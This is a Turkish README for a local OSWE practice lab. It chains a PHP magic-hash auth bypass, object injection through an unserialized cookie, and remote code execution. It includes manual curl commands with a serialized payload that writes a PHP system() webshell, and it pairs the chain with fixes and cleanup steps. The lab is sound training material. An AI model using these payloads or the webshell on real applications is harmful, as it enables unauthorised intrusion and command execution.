# Capstone — Auth Bypass → Object Injection → RCE (tek-tık zincir)

OSWE provası: tek bir uygulamada **iki zafiyeti zincirle**, tamamını **tek Python script**'inde otomatikleştir. Sınavın istediği tam bu.

## Zincir
| Aşama | Zafiyet | Dosya |
|-------|---------|-------|
| 1 | Auth bypass — type juggling / magic hash (`md5() == 0e...`) | `login.php` |
| 2 | PHP object injection — `unserialize(base64_decode(cookie))` → `Avatar::__destruct` webshell yazar | `dashboard.php` |
| 3 | RCE — yazılan webshell | `shell.php` (üretilir) |

**Neden zincir:** Aşama 2'deki dashboard sadece giriş yapmış admin'e açık. Oraya ulaşmak için
önce Aşama 1'deki auth bypass şart. Yani bireysel zafiyetler tek başına yetmiyor — sırayla
bağlamak gerekiyor. OSWE'nin asıl sınadığı beceri.

## Çalıştırma
```bash
cd PHP/Labs/capstone
php -S localhost:8000          # 1. terminal
python3 exploit.py id          # 2. terminal, pip install requests
```
Beklenen: `uid=...` çıktısı. `requests.Session()` session cookie'sini aşamalar arası otomatik taşır.

## Elle doğrulama
```bash
curl -c cj.txt -X POST localhost:8000/login.php --data "password=240610708"
P=$(python3 -c "import base64;print(base64.b64encode(b'O:6:\"Avatar\":2:{s:4:\"path\";s:9:\"shell.php\";s:4:\"data\";s:28:\"<?php system(\$_GET[\x27c\x27]); ?>\";}').decode())")
curl -b cj.txt localhost:8000/dashboard.php -H "Cookie: profile=$P; $(cut -f6- cj.txt | tr '\t' '=')"
curl "localhost:8000/shell.php?c=id"
```
(Python exploit bunların hepsini Session ile temiz halleder — elle curl sadece doğrulama.)

## Fix
- **Aşama 1:** `===` + `hash_equals()`; parolayı güvenli hash'le (bcrypt/argon2), md5 değil.
- **Aşama 2:** `unserialize` yerine `json_decode`; mecbursa `allowed_classes=false`. Cookie'yi imzala (HMAC).
- Genel: her authenticated endpoint'te yetki kontrolü, kullanıcı girdisini tehlikeli sink'e verme.

## Temizlik
```bash
rm -f shell.php
```

## Sıradaki capstone fikirleri
- weak token (reset) → auth bypass → LFI→RCE
- SQLi → kimlik bilgisi sız → PostgreSQL COPY FROM PROGRAM RCE